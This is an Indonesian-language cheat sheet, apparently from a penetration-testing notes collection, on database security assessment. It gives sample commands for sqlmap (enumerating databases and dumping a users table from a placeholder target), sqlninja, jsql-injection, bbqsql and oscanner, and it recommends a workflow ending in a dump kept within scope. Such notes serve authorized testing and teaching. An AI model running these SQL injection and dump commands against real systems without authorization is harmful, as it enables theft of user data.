# 🗄️ Database Assessment

Pengujian keamanan database: injeksi SQL, enumerasi, kredensial lemah.

## Tools Utama & Contoh Penggunaan

### 1. sqlmap — otomatis SQLi → dump
```bash
sqlmap -u 'https://target.com/?id=1' --batch --dbs
sqlmap -u 'https://target.com/?id=1' -D appdb --tables
sqlmap -u 'https://target.com/?id=1' -D appdb -T users --dump
```

### 2. sqlninja — MS-SQL exploitation
```bash
sqlninja -f sqlninja.conf -m test
```

### 3. jsql-injection — GUI SQLi
```bash
jsql-injection
```

### 4. bbqsql — blind SQLi framework
```bash
bbqsql
```

### 5. oscanner — Oracle assessment
```bash
oscanner -s 192.168.1.20 -P 1521
```

## Workflow Rekomendasi
```
identifikasi parameter → sqlmap (deteksi) → enumerasi DB/tabel → dump terbatas sesuai scope
```
